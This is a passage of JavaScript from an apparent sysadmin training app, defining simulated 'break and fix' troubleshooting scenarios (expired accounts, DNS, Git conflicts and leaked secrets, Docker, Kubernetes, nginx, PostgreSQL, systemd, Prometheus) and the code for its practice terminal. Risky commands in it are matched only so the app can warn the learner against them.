 [/^ssh bob@server$/,'Your account has expired; please contact your system administrator.\nConnection closed.'],
 [/^chage -l bob$/,'Last password change: Aug 01, 2026\nPassword expires: never\nAccount expires: Nov 01, 2026'],
 [/^passwd -S bob$/,'bob P 08/01/2026 0 99999 7 -1  (the password itself is valid)'],
 [/^(grep|tail).*\/var\/log\/auth\.log.*$/,'sshd[2210]: pam_unix(sshd:account): account bob has expired (account expired)'],
 [/^id bob$/,'uid=1002(bob) gid=1002(bob) groups=1002(bob)']],
 fix:[[/^chage -E -1 bob$|^chage -E 20(2[7-9]|[3-9]\d)-\d\d-\d\d bob$|^usermod -e "?"? bob$/,'Account expiry removed for bob.\n(ssh bob@server works again)']],
 hints:['Read the exact message: account expired, not password expired.','chage -l bob lists the expiry dates. Account expires: Nov 01, 2026 is already in the past.','Extend it: chage -E -1 bob removes the date (or give a new date with chage -E YYYY-MM-DD bob).'],
 why:'Linux has two separate expiries: the password (can be reset by the user) and the account (set by an admin, good for contractors). chage shows and changes both. Extend access only after the right person approves it, and prefer a new end date over "never".'},
{id:'dns',name:'Temporary failure in name resolution',tag:'Linux',sym:'The server can reach the internet by IP address, but names do not resolve: ping example.com says "Temporary failure in name resolution".',
 cmds:[
 [/^ping -c ?1 8\.8\.8\.8$/,'64 bytes from 8.8.8.8: icmp_seq=1 ttl=117 time=12 ms  (the network works)'],
 [/^ping -c ?1 example\.com$/,'ping: example.com: Temporary failure in name resolution'],
 [/^cat \/etc\/resolv\.conf$/,'nameserver 10.0.0.99'],
 [/^resolvectl status$/,'Link 2 (eth0)\n  Current DNS Server: 10.0.0.99\n  DNS Servers: 10.0.0.99'],
 [/^(nslookup|dig) example\.com$/,';; connection timed out; no servers could be reached  (10.0.0.99 does not answer)'],
 [/^dig @1\.1\.1\.1 example\.com \+short$|^nslookup example\.com 1\.1\.1\.1$/,'203.0.113.50  (this DNS server works)']],
 fix:[[/^resolvectl dns eth0 (1\.1\.1\.1|8\.8\.8\.8|9\.9\.9\.9)( .*)?$/,'DNS for eth0 set to 1.1.1.1'],
      [/^ping -c ?1 example\.com$/,'64 bytes from example.com (203.0.113.50): icmp_seq=1 ttl=56 time=18 ms']],
 fixOrder:1,
 hints:['Ping by IP works, ping by name fails. The problem is DNS, not the network.','/etc/resolv.conf points to 10.0.0.99, which does not answer. Another DNS server (1.1.1.1) works.','Set a working resolver: resolvectl dns eth0 1.1.1.1, then ping the name again.'],
 why:'Split the problem: IP works means routing is fine, name fails means DNS. Check which resolver is configured, test it with dig or nslookup, and test a known-good one. In production, fix it in the network config (netplan, NetworkManager, DHCP), because resolvectl changes can be lost on reboot.'}
,{id:'gitconf',name:'Merge conflict',tag:'Git',sym:'git merge feature stops with "CONFLICT (content): Merge conflict in app.py". Resolve it and finish the merge.',
 cmds:[
 [/^git status$/,'You have unmerged paths.\n  (fix conflicts and run "git commit")\nUnmerged paths:\n\tboth modified:   app.py'],
 [/^git diff$/,'<<<<<<< HEAD\nTIMEOUT = 30\n=======\nTIMEOUT = 60\n>>>>>>> feature'],
 [/^cat app\.py$/,'<<<<<<< HEAD\nTIMEOUT = 30\n=======\nTIMEOUT = 60\n>>>>>>> feature'],
 [/^git merge --abort$/,'Merge aborted. (Safe, but the conflict is still waiting for you next time.)'],
 [/^git commit.*$/,'error: Committing is not possible because you have unmerged files. Resolve and git add them first.']],
 fix:[[/^(nano|vim?|code) app\.py$|^sed -i .*app\.py$/,'markers removed. app.py now contains: TIMEOUT = 60'],
      [/^git add app\.py$|^git add \.$/,'(app.py marked as resolved)'],
      [/^git commit( -m? ?.*)?$|^git merge --continue$/,'[main 9a1c3e2] Merge branch \'feature\'']],
 fixOrder:1,
 hints:['git status names the file with the conflict. Open it and look for the <<<<<<<, ======= and >>>>>>> lines.','Between the markers are both versions. Decide what the final line should be, and delete all three marker lines.','After editing: git add app.py, then git commit (or git merge --continue).'],
 why:'A conflict means both branches changed the same lines. Git cannot guess which you want, so it writes both with markers. You edit the file to the correct final result, remove the markers, add it to say "resolved", then commit. git merge --abort gets you back to before the merge if you want to start over.'},
{id:'gitpush',name:'Push rejected (non-fast-forward)',tag:'Git',sym:'git push says "rejected: non-fast-forward" because the remote has commits you do not have. Fix it without destroying anyone\'s work.',
 cmds:[
 [/^git push$/,'! [rejected]        main -> main (non-fast-forward)\nhint: Updates were rejected because the tip of your current branch is behind its remote counterpart.'],
 [/^git status$/,'Your branch and \'origin/main\' have diverged, and have 1 and 2 different commits each.'],
 [/^git log --oneline --graph --all$/,'* 4d2e1aa (origin/main) Fix typo in README (a teammate)\n* 7b9c0f3 Update pipeline (a teammate)\n| * 1c8a5d2 (HEAD -> main) Add health check (you)\n|/'],
 [/^git push (--force|-f)( origin main)?$/,'Stopped. A force push would erase your teammates\' two commits from the remote. Do not do this. Pull first.']],
 fix:[[/^git pull( --rebase)?( origin main)?$/,'Successfully rebased and updated refs/heads/main.\n(your commit now sits on top of your teammates\' commits)'],
      [/^git push( origin main)?$/,'To github.com:acme/app.git\n   4d2e1aa..e5f6a7b  main -> main']],
 fixOrder:1,
 hints:['The remote has commits you do not have yet. Look at the graph with git log --oneline --graph --all.','Two teammate commits are on origin/main. Pushing as-is would lose them, so Git refuses.','git pull --rebase to put your commit on top of theirs, then git push.'],
 why:'The rejection protects shared history. Pull (or pull --rebase) to bring in the new commits, then push. Force-push only on your own private branch, and prefer --force-with-lease if you must, because plain --force can delete other people\'s work.'},
{id:'gitsecret',name:'Secret committed to Git',tag:'Git',sym:'A teammate noticed that .env with an AWS access key was committed and pushed to the repo. Do the right steps in the right order.',
 cmds:[
 [/^git log --stat -1$/,'commit 3f9a2b7  Add config\n .env | 2 ++'],
 [/^cat \.env$/,'AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\nAWS_SECRET_ACCESS_KEY=(hidden here)'],
 [/^cat \.gitignore$/,'node_modules/\n(.env is not listed)'],
 [/^git rm --cached \.env$/,'rm \'.env\'  (the key is still in old commits and cannot be assumed safe!)'],
 [/^git commit.*$/,'(commit made, but the key is still live and still in history. Revoke it first.)']],
 fix:[[/^aws iam delete-access-key --access-key-id AKIAIOSFODNN7EXAMPLE --user-name \S+$|^aws iam update-access-key --access-key-id AKIAIOSFODNN7EXAMPLE --status Inactive --user-name \S+$/,'Key AKIAIOSFODNN7EXAMPLE is no longer valid. (A new key can be created and stored in a secret manager.)'],
      [/^git rm --cached \.env$/,'rm \'.env\'  (file is no longer tracked)'],
      [/^echo "?\.env"? >> \.gitignore$/,'.env added to .gitignore'],
      [/^git commit( -a)?( -m? ?.*)?$/,'[main 6b7c8d9] Stop tracking .env']],
 fixOrder:1,
 hints:['Think about the order. Anyone who cloned or scraped the repo already has the key.','Step one is not Git at all: make the leaked key useless by revoking it in AWS.','Revoke the key, git rm --cached .env, add .env to .gitignore, commit. Then create a new key and keep it in a secret manager.'],
 why:'Deleting the file does not remove the secret: it stays in history and in every clone. Treat any pushed secret as stolen. Revoke or rotate first, then clean up the repo, then prevent a repeat (.gitignore, a pre-commit scanner such as gitleaks, push protection). Rewriting history is optional extra clean-up, never the fix.'},
{id:'dockerport',name:'Port is already allocated',tag:'Docker',sym:'docker run -d -p 8080:80 nginx fails with "port is already allocated". Get a web server running.',
 cmds:[
 [/^docker run -d -p 8080:80 nginx$/,'docker: Error response from daemon: driver failed programming external connectivity on endpoint: Bind for 0.0.0.0:8080 failed: port is already allocated.'],
 [/^docker ps$/,'CONTAINER ID  IMAGE     PORTS                  NAMES\nc4f8a1b2d3e4  httpd     0.0.0.0:8080->80/tcp   old-web'],
 [/^(ss|netstat) -(tlnp|tulpn|ltnp)( \| grep :?8080)?$/,'LISTEN 0 4096 0.0.0.0:8080 users:(("docker-proxy",pid=2210))'],
 [/^docker logs old-web$/,'(an old test web server, nobody needs it)']],
 fix:[[/^docker run -d -p (8081|8082|8888|9090):80( --name \S+)? nginx$|^docker stop old-web$/,'done. (Either a free port is used, or the old container is stopped and port 8080 is free again.)']],
 fixMode:'any',
 hints:['The error says another thing already holds host port 8080.','docker ps shows the old-web container publishing 8080.','Either use a different host port (-p 8081:80) or stop old-web first. Never kill docker-proxy by hand.'],
 why:'A host port can be bound only once. Find who holds it (docker ps, ss -tlnp) before choosing. Pick another host port, or stop the old container if it is no longer needed. The container side (:80) can repeat in many containers, since each has its own network.'},
{id:'dockerdisk',name:'Docker host is out of disk',tag:'Docker',sym:'Builds fail with "no space left on device" on the Docker host. Reclaim space without deleting data you need.',
 cmds:[
 [/^df -h \/var\/lib\/docker$|^df -h$/,'/dev/sda1   50G   49G   0  100% /'],
 [/^docker system df$/,'TYPE            TOTAL  ACTIVE  SIZE    RECLAIMABLE\nImages          48     6       21.3GB  17.9GB (84%)\nContainers      15     3       1.2GB   1.1GB (91%)\nLocal Volumes   9      4       8.4GB   2.0GB (24%)\nBuild Cache     120    0       14.6GB  14.6GB'],
 [/^docker volume ls$/,'local  pgdata  (used by the running database)\nlocal  uploads\nlocal  old_test_1 ... old_test_5'],
 [/^docker system prune( -a)? --volumes( -f)?$|^docker system prune --volumes( -a)?( -f)?$/,'Stopped. This would also delete unused volumes. Make sure no database data lives in a volume that is not attached right now. Volumes are data, not cache.']],
 fix:[[/^docker system prune( -a)?( -f)?$/,'Deleted stopped containers, unused networks, dangling images and build cache.\nTotal reclaimed space: 33.4GB\n/dev/sda1   50G   16G   32G  34% /\n(volumes were left alone)']],
 hints:['docker system df shows how much is reclaimable and where.','Most of it is images, stopped containers and build cache. Volumes hold data, so be careful with those.','docker system prune -a (or without -a). Do not add --volumes unless you have checked.'],
 why:'Docker keeps old images, stopped containers and build cache forever. prune cleans those. Volumes may contain real data (databases, uploads), so --volumes is a separate, deliberate decision. Prevent a repeat with a scheduled prune on build servers and a disk alert at 80%.'},
{id:'dockercrlf',name:'Container exits: no such file or directory',tag:'Docker',sym:'Your container exits at once. The log says "exec /app/start.sh: no such file or directory", but the file is clearly in the image. It was written on Windows.',
 cmds:[
 [/^docker ps -a$/,'app   Exited (255) 2 seconds ago'],
 [/^docker logs app$/,'exec /app/start.sh: no such file or directory'],
 [/^ls -l start\.sh$/,'-rwxr-xr-x 1 me me 120 start.sh  (the file exists and is executable)'],
 [/^head -1 start\.sh \| cat -A$/,'#!/bin/sh^M$   (the ^M is a Windows carriage return)'],
 [/^file start\.sh$/,'start.sh: POSIX shell script, ASCII text executable, with CRLF line terminators']],
 fix:[[/^(sed -i 's\/\\r\$\/\/' start\.sh|sed -i "s\/\\r\$\/\/" start\.sh|dos2unix start\.sh)$/,'start.sh now has Unix line endings (LF)'],
      [/^docker build -t app \.$/,'Successfully built. Rerun the container: it starts and stays up.']],
 fixOrder:1,
 hints:['The file exists, so the real message is about the interpreter on the first line.','file start.sh says CRLF line terminators. The shebang becomes #!/bin/sh followed by a hidden carriage return, which is not an existing program.','Convert it: dos2unix start.sh (or sed -i \'s/\\r$//\' start.sh), then rebuild: docker build -t app .'],
 why:'Windows ends lines with CRLF, Linux with LF. The hidden CR makes the shebang point to "/bin/sh\\r", which does not exist, and the error looks like the script is missing. Stop it for good with a .gitattributes rule (*.sh text eol=lf) and an editor set to LF.'},
{id:'k8spend',name:'Pod stuck in Pending',tag:'Kubernetes',sym:'A new worker pod stays Pending and never starts. No crash, no logs.',
 cmds:[
 [/^kubectl get pods?$/,'NAME                     READY   STATUS    RESTARTS   AGE\nworker-7c9d5b6f4-t8k2p   0/1     Pending   0          12m'],
 [/^kubectl describe pods?( worker\S*)?$/,'Events:\n  Warning  FailedScheduling  0/3 nodes are available: 3 Insufficient cpu.\nRequests:\n  cpu:  4'],
 [/^kubectl get nodes$/,'3 nodes, Ready'],
 [/^kubectl describe nodes?$|^kubectl top nodes?$/,'Each node: 2 CPUs allocatable (1.7 free). The pod asks for 4 CPUs, so no node can fit it.'],
 [/^kubectl logs worker\S*$/,'(no logs: the container never started)']],
 fix:[[/^kubectl set resources (deploy|deployment)[\/ ]worker .*--requests=cpu=(\d+m|0?\.\d+|1)( .*)?$/,'deployment.apps/worker resource requirements updated\nnew pod worker-8d7e6c5f4-x9y1z is Running']],
 hints:['Pending means no node was chosen. The Events section of describe says why.','FailedScheduling: Insufficient cpu. The pod requests 4 CPUs but each node has only 2.','Lower the request to what the app really needs: kubectl set resources deployment/worker --requests=cpu=500m (or add bigger nodes).'],
 why:'The scheduler places a pod only where its requests fit. A huge request on small nodes leaves it Pending forever. Set requests from measured use, and use limits for the ceiling. Other Pending causes: no matching node selector or taint, or an unbound PersistentVolumeClaim; describe shows all of them.'},
{id:'k8ssvc',name:'Service has no endpoints',tag:'Kubernetes',sym:'Pods are Running and healthy, but connecting to the web Service gives connection refused or timeouts.',
 cmds:[
 [/^kubectl get pods?( --show-labels)?$/,'NAME                   READY  STATUS   LABELS\nweb-5c8d7f6b9-q7w2e    1/1    Running  app=webapp,pod-template-hash=5c8d7f6b9'],
 [/^kubectl get (endpoints|ep)( web)?$/,'NAME   ENDPOINTS   AGE\nweb    <none>      20m'],
 [/^kubectl describe (svc|service)( web)?$/,'Name: web\nSelector: app=web\nPort: 80/TCP\nEndpoints: <none>'],
 [/^kubectl get (svc|service)( web)? -o yaml$/,'spec:\n  selector:\n    app: web']],
 fix:[[/^kubectl patch (svc|service) web -p '\{"spec": ?\{"selector": ?\{"app": ?"webapp"\}\}\}'$|^kubectl edit (svc|service) web$/,'service/web patched\nendpoints: 10.244.1.17:8080']],
 hints:['A Service sends traffic only to pods whose labels match its selector. Check endpoints first.','Endpoints are <none>. The Service selects app=web, but the pod is labelled app=webapp.','Make them match: patch the Service selector to app=webapp (kubectl patch svc web -p \'{"spec":{"selector":{"app":"webapp"}}}\').'],
 why:'kubectl get endpoints is the fastest check for "Service not reaching pods". Empty endpoints = selector/label mismatch (or pods not Ready, or wrong port). Keep labels and selectors generated from one source (Helm values or Kustomize) so they cannot drift.'},
{id:'k8sprobe',name:'Pod Running but not Ready',tag:'Kubernetes',sym:'The api pod is Running but READY shows 0/1, and the Service sends it no traffic. The app itself seems fine.',
 cmds:[
 [/^kubectl get pods?$/,'NAME                  READY  STATUS   RESTARTS\napi-6d9c7b5f4d-x2k8q  0/1    Running  0'],
 [/^kubectl describe pods?( api\S*)?$/,'Readiness probe failed: HTTP probe failed with statuscode: 404\nReadiness: http-get http://:3000/healthz delay=5s period=10s'],
 [/^kubectl logs( pod\/)?api\S*$/,'GET /healthz 404\nGET /healthz 404\nListening on :3000, health route is /health'],
 [/^kubectl exec .*curl .*\/health$/,'200 OK']],
 fix:[[/^kubectl edit (deploy|deployment)[\/ ]api$|^kubectl patch (deploy|deployment) api .*\/health.*$/,'readinessProbe path changed from /healthz to /health\nnew pod api-7b8c9d6f5-m4n2p is Ready (1/1)']],
 hints:['Running is not Ready. The readiness probe decides whether traffic is sent.','Events say the probe got 404 on /healthz. The app log shows its health route is /health.','Fix the probe path to /health in the deployment (kubectl edit deployment/api).'],
 why:'Readiness controls traffic, liveness controls restarts. A wrong probe path or port keeps a healthy app out of rotation (readiness) or restarts it forever (liveness). Test the probe URL with curl from inside the pod before you commit it to the manifest.'},
{id:'nginx403',name:'403 Forbidden from nginx',tag:'Nginx',sym:'A new site returns 403 Forbidden. The files exist and nginx is running.',
 cmds:[
 [/^curl -I http:\/\/localhost$/,'HTTP/1.1 403 Forbidden\nServer: nginx'],
 [/^tail( -n? ?\d+)? \/var\/log\/nginx\/error\.log$/,'open() "/var/www/html/index.html" failed (13: Permission denied)'],
 [/^ls -ld \/var\/www\/html$/,'drwx------ 2 root root 4096 /var/www/html'],
 [/^ls -l \/var\/www\/html$/,'-rw-r--r-- 1 root root 612 index.html'],
 [/^namei -l \/var\/www\/html\/index\.html$/,'drwxr-xr-x root root /\ndrwxr-xr-x root root var\ndrwxr-xr-x root root www\ndrwx------ root root html   <- nginx (www-data) cannot enter this folder\n-rw-r--r-- root root index.html'],
 [/^chmod -R 777 \/var\/www\/html$/,'That "works" but lets every user on the machine change your site. Use 755 on folders and 644 on files.'],
 [/^ps aux \| grep nginx$/,'root 801 nginx: master\nwww-data 802 nginx: worker (runs as www-data)']],
 fix:[[/^chmod (755|a\+rx|o\+rx|o\+x) \/var\/www\/html$|^chmod -R (u=rwX,go=rX|755) \/var\/www\/html$|^chown -R www-data:www-data \/var\/www\/html$/,'permissions fixed. curl -I http://localhost now returns 200 OK']],
 hints:['Nginx\'s error log gives the real reason, not just 403.','Permission denied on index.html. The nginx worker runs as www-data, so every folder on the path must be enterable by it.','namei -l shows /var/www/html is 700 root. Run chmod 755 /var/www/html.'],
 why:'A web server needs execute (x) on every directory along the path and read (r) on the file. namei -l shows the permissions of every part of a path at once. Fix the minimum (755 folders, 644 files). 777 is never the answer. (On RHEL-type systems, also check SELinux contexts.)'},
{id:'nginxconf',name:'nginx -t reports a syntax error',tag:'Nginx',sym:'You edited the site config and nginx -t fails. The live site is still serving the old config. Fix it and reload without downtime.',
 cmds:[
 [/^nginx -t$/,'nginx: [emerg] directive "proxy_pass" is not terminated by ";" in /etc/nginx/sites-enabled/shop:8\nnginx: configuration file /etc/nginx/nginx.conf test failed'],
 [/^cat -n \/etc\/nginx\/sites-enabled\/shop$/,'6  location / {\n7    proxy_set_header Host $host;\n8    proxy_pass http://127.0.0.1:3000\n9  }'],
 [/^systemctl status nginx$/,'Active: active (running)  (still running the old, valid config)'],
 [/^systemctl restart nginx$/,'Do not restart with a broken config: nginx would fail to start and the site would go down. Test first with nginx -t.']],
 fix:[[/^sed -i .*\/etc\/nginx\/sites-enabled\/shop$|^nano \/etc\/nginx\/sites-enabled\/shop$|^vim? \/etc\/nginx\/sites-enabled\/shop$/,'line 8 now ends with a semicolon'],
      [/^nginx -t$/,'nginx: the configuration file syntax is ok\nnginx: configuration file test is successful'],
      [/^systemctl reload nginx$|^nginx -s reload$/,'reloaded. New config is live, no connections dropped.']],
 fixOrder:1,
 hints:['The error names the file and line: sites-enabled/shop line 8.','View the file with line numbers. A directive on line 8 is missing its ending ;','Add the semicolon, run nginx -t until it says ok, then systemctl reload nginx.'],
 why:'Every nginx directive ends with a semicolon. Always run nginx -t before a reload or restart. A running nginx keeps its old config, so reload (not restart) applies the new one without dropping connections, and nginx refuses to reload an invalid one.'},
{id:'pgconn',name:'no pg_hba.conf entry',tag:'Database',sym:'The app server (10.0.0.5) cannot connect to PostgreSQL on the database server. The error mentions pg_hba.conf. Allow only what is needed.',
 cmds:[
 [/^psql -h db -U app shop$/,'psql: error: connection to server at "db" (10.0.0.9), port 5432 failed: FATAL:  no pg_hba.conf entry for host "10.0.0.5", user "app", database "shop", no encryption'],
 [/^ss -tlnp \| grep 5432$|^ss -tlnp$/,'LISTEN 0 244 0.0.0.0:5432 users:(("postgres",pid=700))  (the server accepts network connections)'],
 [/^cat \/etc\/postgresql\/16\/main\/pg_hba\.conf$|^grep -v '\^#' \/etc\/postgresql\/16\/main\/pg_hba\.conf$/,'local all postgres peer\nlocal all all peer\nhost all all 127.0.0.1/32 scram-sha-256\n(no line for 10.0.0.0/24)'],
 [/^echo .*(trust|0\.0\.0\.0\/0).*pg_hba\.conf$/,'Stop. "trust" lets anyone connect with no password, and 0.0.0.0/0 means the whole internet. Allow one subnet with scram-sha-256.']],
 fix:[[/^echo "?host +shop +app +10\.0\.0\.\d+(\/\d+)? +scram-sha-256"? >> \S*pg_hba\.conf$|^nano \S*pg_hba\.conf$/,'added: host shop app 10.0.0.0/24 scram-sha-256'],
      [/^systemctl reload postgresql$/,'configuration reloaded. psql -h db -U app shop now asks for the password and connects.']],
 fixOrder:1,
 hints:['This is a rule problem, not a network problem: the server is reachable and answered with a clear message.','pg_hba.conf lists who may connect from where. There is no line for 10.0.0.5 / user app / database shop.','Add host shop app 10.0.0.0/24 scram-sha-256 to pg_hba.conf, then systemctl reload postgresql.'],
 why:'pg_hba.conf is PostgreSQL\'s host-based firewall: type, database, user, address, method. Rules are read top to bottom. Be specific (one database, one user, one subnet, scram-sha-256). Never use trust or 0.0.0.0/0 to make an error go away. Reload applies it without dropping existing sessions.'},
{id:'systemduser',name:'Service fails with status=217/USER',tag:'Linux',sym:'A new systemd service for your app will not start. status shows 217/USER.',
 cmds:[
 [/^systemctl status app$/,'Active: failed (Result: exit-code)\n  Process: ExecStart=/opt/app/run (code=exited, status=217/USER)'],
 [/^journalctl -xeu app( --no-pager)?$/,'app.service: Failed to determine user credentials: No such process\napp.service: Failed at step USER spawning /opt/app/run: No such process'],
 [/^systemctl cat app$/,'[Service]\nUser=app\nExecStart=/opt/app/run'],
 [/^id app$/,'id: \'app\': no such user'],
 [/^getent passwd app$/,'(no such user)']],
 fix:[[/^useradd (-r|--system)( -s \/usr\/sbin\/nologin| --shell \/usr\/sbin\/nologin)?( -M)? app$|^useradd (-r|--system) -s \/usr\/sbin\/nologin app$/,'system user app created (no login shell)'],
      [/^systemctl restart app$|^systemctl start app$/,'app started. Active: active (running)']],
 fixOrder:1,
 hints:['217 is a specific systemd error: it could not switch to the configured user.','The unit says User=app, but id app says no such user.','Create a service account: useradd -r -s /usr/sbin/nologin app, then systemctl restart app.'],
 why:'systemd status codes tell you which step failed: 203 = exec failed, 217 = user problem, 200 = setup problem. Services should run as their own non-login user, not root. -r makes a system account and /usr/sbin/nologin stops anyone logging in as it.'},
{id:'promdown',name:'Prometheus target is DOWN',tag:'Monitoring',sym:'Prometheus shows the web1 node_exporter target as DOWN with "connection refused", but the exporter service is running on web1.',
 cmds:[
 [/^curl http:\/\/web1:9100\/metrics$/,'curl: (7) Failed to connect to web1 port 9100: Connection refused'],
 [/^systemctl status node_exporter$/,'Active: active (running)\nExecStart=/usr/local/bin/node_exporter --web.listen-address=127.0.0.1:9100'],
 [/^ss -tlnp \| grep 9100$/,'LISTEN 0 4096 127.0.0.1:9100 users:(("node_exporter",pid=905))   (only localhost!)'],
 [/^curl http:\/\/localhost:9100\/metrics$/,'# HELP node_cpu_seconds_total ...  (works locally)'],
 [/^systemctl cat node_exporter$/,'ExecStart=/usr/local/bin/node_exporter --web.listen-address=127.0.0.1:9100']],
 fix:[[/^(systemctl edit node_exporter|sed -i .*listen-address.*node_exporter.*service)$/,'listen address changed to 10.0.0.21:9100 (the internal interface)'],
      [/^systemctl (daemon-reload && systemctl )?restart node_exporter$/,'node_exporter restarted, listening on 10.0.0.21:9100\nPrometheus target web1:9100 is UP']],
 fixOrder:1,
 hints:['The service runs, and works from localhost, but not from the Prometheus server.','ss -tlnp shows it listens on 127.0.0.1:9100, which accepts only local connections.','Change --web.listen-address to the server\'s internal address (or 0.0.0.0:9100 behind a firewall), then restart node_exporter.'],
 why:'Listening on 127.0.0.1 means local only. For remote scraping, bind to an internal interface and limit who can reach port 9100 with a firewall, because metrics reveal a lot about a server. The same symptom with a timeout instead of refused would point to a firewall instead.'}
];
var BFST=null;
function bfDone(){return lsGet('fix',{})}
function bfList(){
  var dn=bfDone(),n=Object.keys(dn).length;
  ovOpen('<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>Break and fix</h2><p>Real things that break. Each scenario starts with a symptom. Type diagnosis commands in the practice terminal, find the cause, then apply the fix. Nothing real runs here. <b>'+n+' of '+BF.length+' solved.</b></p><div style="display:grid;gap:8px">'+BF.map(function(s){return '<button class="btn" type="button" data-bfs="'+s.id+'">'+(dn[s.id]?'✓ ':'')+esc(s.name)+' · '+esc(s.tag)+'</button>'}).join('')+'</div>','Break and fix');
}
function bfOpen(id){
  var s=BF.filter(function(x){return x.id===id})[0];if(!s)return;
  BFST={s:s,log:['Type a command and press Enter. Try: help'],hint:0,fixed:{},done:!!bfDone()[id],shown:false};bfShow();
}
function bfShow(){
  var S=BFST,s=S.s,total=s.fix.length,got=Object.keys(S.fixed).length;
  var need=s.fixMode==='any'?1:total;
  var h='<button class="btn ov-x" type="button" data-ovx="1">Close</button><h2>'+esc(s.name)+' <span class="muted">· '+esc(s.tag)+'</span></h2><div class="idea"><b>Symptom</b>'+esc(s.sym)+'</div>';
  h+='<div class="term" id="bfTerm"><div class="term-h"><span>Practice terminal</span><span>'+(S.done?'Solved':(s.fixMode==='any'?'fix: 1 step':'fix: '+got+' of '+total+' steps'))+'</span></div><pre class="term-log" id="bfLog" style="max-height:220px">'+esc(S.log.join('\n'))+'</pre><div class="term-r"><input id="bfIn" type="text" autocomplete="off" autocapitalize="off" spellcheck="false" aria-label="Type a command" placeholder="type a command"><button class="btn" type="button" data-bfr="1">Run</button></div></div>';
  h+='<div style="display:flex;gap:8px;flex-wrap:wrap"><button class="btn" type="button" data-bfh="1">'+(S.hint<s.hints.length?'Hint '+(S.hint+1)+' of '+s.hints.length:'No more hints')+'</button><button class="btn" type="button" data-bfx="1">Show the fix</button><button class="btn" type="button" data-bfl="1">All scenarios</button></div>';
  if(S.done||S.shown)h+='<div class="idea"><b>'+(S.done?'Solved. Why it happened':'The fix, explained')+'</b>'+(S.shown&&!S.done?esc(s.hints[2])+' ':'')+esc(s.why)+'</div>';
  ovOpen(h,'Break and fix');
  var l=$('#bfLog');if(l)l.scrollTop=l.scrollHeight;
}
function bfRun(v){
  var S=BFST;if(!S)return;v=(v||'').replace(/\s+/g,' ').trim().replace(/^sudo /,'');if(!v)return;
  var s=S.s,out=null,i;S.log.push('$ '+v);
  if(v==='help'){out='Try commands a real admin would use to look around (status, logs, describe, df, ss ...). Use Hint if you are stuck.'}
  else{
    for(i=0;i<s.fix.length&&out==null;i++){if(s.fix[i][0].test(v)&&(!s.fixOrder||i===0||S.fixed[i-1])){S.fixed[i]=1;out=s.fix[i][1]}}
    for(i=0;i<s.cmds.length&&out==null;i++){if(s.cmds[i][0].test(v))out=s.cmds[i][1]}
  }
  if(out==null)out='Nothing useful comes from that here. Look at the symptom, then check status and logs first.';
  S.log.push(out,'');
  var need=s.fixMode==='any'?1:s.fix.length;
  if(!S.done&&Object.keys(S.fixed).length>=need){S.done=true;var d=bfDone();d[s.id]=1;lsSet('fix',d);S.log.push('Fixed. Well done.','')}
  bfShow();var inp=$('#bfIn');if(inp)inp.focus();
}
document.addEventListener('keydown',function(e){if(e.key==='Enter'&&e.target&&e.target.id==='bfIn'){e.preventDefault();bfRun(e.target.value)}});
document.addEventListener('click',function(e){var t=e.target.closest&&e.target.closest('button');if(!t)return;var d=t.dataset;
  if(d.bf){bfList();return}
  if(d.bfs){bfOpen(d.bfs);return}
  if(d.bfl){bfList();return}
  if(d.bfr){var i=$('#bfIn');bfRun(i?i.value:'');return}
  if(d.bfh&&BFST){if(BFST.hint<BFST.s.hints.length){BFST.log.push('Hint: '+BFST.s.hints[BFST.hint],'');BFST.hint++}bfShow();return}
  if(d.bfx&&BFST){BFST.shown=true;bfShow();return}
});
var BFF='';
function bfSecHTML(){
  var dn=bfDone(),n=Object.keys(dn).length,pct=Math.round(n/BF.length*100),tg=[];BF.forEach(function(x){if(tg.indexOf(x.tag)<0)tg.push(x.tag)});
  var chips='<div class="bfchips" role="group" aria-label="Filter by topic">'+['All'].concat(tg).map(function(t){var on=(t==='All'&&!BFF)||t===BFF;return '<button class="btn'+(on?' on':'')+'" type="button" aria-pressed="'+on+'" data-bff="'+(t==='All'?'':esc(t))+'">'+esc(t)+'</button>'}).join('')+'</div>';
  return '<div class="socbox bfsec" id="bfsec"><b>Break and fix</b><span>Real things break. Each scenario gives you a symptom and a practice terminal. Diagnose the cause with the commands an admin would use, then fix it. '+n+' of '+BF.length+' solved.</span><div class="term-bar" aria-hidden="true"><i style="width:'+pct+'%"></i></div>'+chips+'<div class="nugrid">'+BF.filter(function(x){return !BFF||x.tag===BFF}).map(function(x){return '<div class="nu"><span class="nu-t">'+esc(x.tag)+(dn[x.id]?' · Solved ✓':'')+'</span><b>'+esc(x.name)+'</b><span>'+esc(x.sym.split('. ')[0].replace(/\.$/,'')+'.')+'</span><button class="btn go" type="button" data-bfs="'+x.id+'"><span>'+(dn[x.id]?'Try again':'Start')+'</span><span aria-hidden="true">→</span></button></div>'}).join('')+'</div></div>'}
var _rhbf=renderHome;renderHome=function(){_rhbf();var h=document.querySelector('#home');if(!h)return;
  var ex=h.querySelector('.hextra');if(ex&&!ex.querySelector('[data-bfgo]'))ex.insertAdjacentHTML('beforeend','<button class="btn" type="button" data-bfgo="1">Break and fix ('+Object.keys(bfDone()).length+'/'+BF.length+')</button>');
  if(!h.querySelector('.bfsec')){var dv=h.querySelector('.devbox')||h.querySelector('.socbox');if(dv)dv.insertAdjacentHTML('beforebegin',bfSecHTML())}};
document.addEventListener('click',function(e){var c=e.target.closest&&e.target.closest('[data-bff]');if(c){BFF=c.dataset.bff;var x0=document.getElementById('bfsec');if(x0){x0.outerHTML=bfSecHTML();var nb=document.querySelector('#bfsec [data-bff].on');if(nb)nb.focus()}return}var t=e.target.closest&&e.target.closest('[data-bfgo]');if(!t)return;var x=document.getElementById('bfsec');if(x)x.scrollIntoView({behavior:'smooth',block:'start'})});
var _ovcbf=ovClose;ovClose=function(){_ovcbf();var x=document.getElementById('bfsec');if(x){x.outerHTML=bfSecHTML()}var g=document.querySelector('[data-bfgo]');if(g)g.textContent='Break and fix ('+Object.keys(bfDone()).length+'/'+BF.length+')'};

try{renderNav2()}catch(e){}
try{if(hmOn)renderHome();else if(cur&&$('#card'))renderCard()}catch(e){}
})();
